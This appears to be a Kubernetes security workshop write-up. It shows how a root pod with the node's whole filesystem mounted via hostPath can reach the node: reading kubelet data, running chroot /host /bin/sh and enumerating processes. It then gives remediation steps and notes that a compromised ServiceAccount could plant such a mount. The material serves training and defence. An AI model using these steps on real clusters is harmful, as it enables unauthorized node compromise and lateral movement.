# Writeup 03 - Node Compromise via hostPath and chroot

## Goal

In this lab, you will see how a dangerous `hostPath` mount can allow an attacker to access the Kubernetes node's filesystem from inside a container.

This is not a magical container escape. It works because the deployment intentionally mounts the entire node root filesystem into the container.

## Prerequisites

`vulnerable-web` should be deployed.

Get the pod name:

```bash
kubectl get pods -n workshop
```

Exec into the pod:

```bash
kubectl exec -it -n workshop <vulnerable-web-pod> -- /bin/sh
```

## Step 1 - Confirm that you are inside the container

Inside the pod:

```bash
hostname
whoami
pwd
ls /
```

You should see that you are root inside the container:

```text
root
```

## Step 2 - Find the hostPath mount

List `/host`:

```bash
ls /host
```

You should see directories that look like a Linux root filesystem:

```text
bin
boot
dev
etc
home
proc
run
sys
tmp
usr
var
```

This is not the container's normal filesystem. It is the Kubernetes node's `/`, mounted into the container.

The deployment contains:

```yaml
volumeMounts:
- name: host-root
  mountPath: /host

volumes:
- name: host-root
  hostPath:
    path: /
    type: Directory
```

## Step 3 - Read files from the node

Try to read the node's OS information:

```bash
cat /host/etc/os-release
```

List kubelet data:

```bash
ls /host/var/lib/kubelet
ls /host/var/lib/kubelet/pods
```

Here, you can see data that the Kubernetes node uses to manage pods.

## Step 4 - Change root with chroot

Run:

```bash
chroot /host /bin/sh
```

After this, the shell uses `/host` as its new `/`.

Confirm:

```bash
hostname
cat /etc/os-release
ls /var/lib/kubelet/pods
```

You are now in a shell environment where the node's root filesystem is the root filesystem.

## Step 5 - Enumerate what is running on the node

Try:

```bash
ps aux
mount
ls /var/lib/kubelet/pods
ls /var/lib/containerd
```

In Minikube, some tools or directories may differ depending on the runtime and version. The important point is that you can see files and directories that belong to the node, not only the container.


## Why does this work?

The container runs as root:

```yaml
securityContext:
  runAsUser: 0
```

At the same time, the entire node root filesystem is mounted into the container:

```yaml
hostPath:
  path: /
```

This means the root process inside the container can read and potentially modify files on the node through `/host`.

`chroot /host /bin/sh` makes `/host` behave as `/` in the new shell. This gives the feeling of being "on the node", because the filesystem you are navigating is the node's filesystem.

## What did we learn?

- `hostPath` can be very dangerous, especially when the entire `/` is mounted.
- Root inside the container becomes much more dangerous when combined with host mounts.
- Container isolation depends on multiple layers. If you intentionally give the container the host filesystem, much of that isolation disappears.
- Kubernetes securityContext and volumes must be reviewed together.

## Remediation

- Never mount the host's `/` into a regular application pod.
- Avoid `hostPath` unless there is a strong reason to use it.
- If `hostPath` must be used, mount only the exact directory that is required, preferably read-only.
- Run containers as non-root.
- Use Pod Security Standards, admission controllers, or policy tools to block dangerous `hostPath` mounts.
- Monitor and review workloads that request host access.

## Other paths an attacker might investigate

Finding the node's entire root filesystem already mounted inside a container is uncommon in real environments. However, a similar path can appear if an attacker compromises a ServiceAccount with permission to create pods or update deployments.

For example, imagine the previous lab led to a ServiceAccount that could modify workloads. An attacker could create a new pod, or patch an existing deployment, so that the node's filesystem is mounted into the pod with a dangerous `hostPath` volume. After that pod starts, the attacker could move laterally into it and access the node filesystem through the mount.

This is why write access to workloads can be high impact. The permission to create or update pods is not just an application deployment permission; in weakly controlled clusters, it can become a path to node compromise.
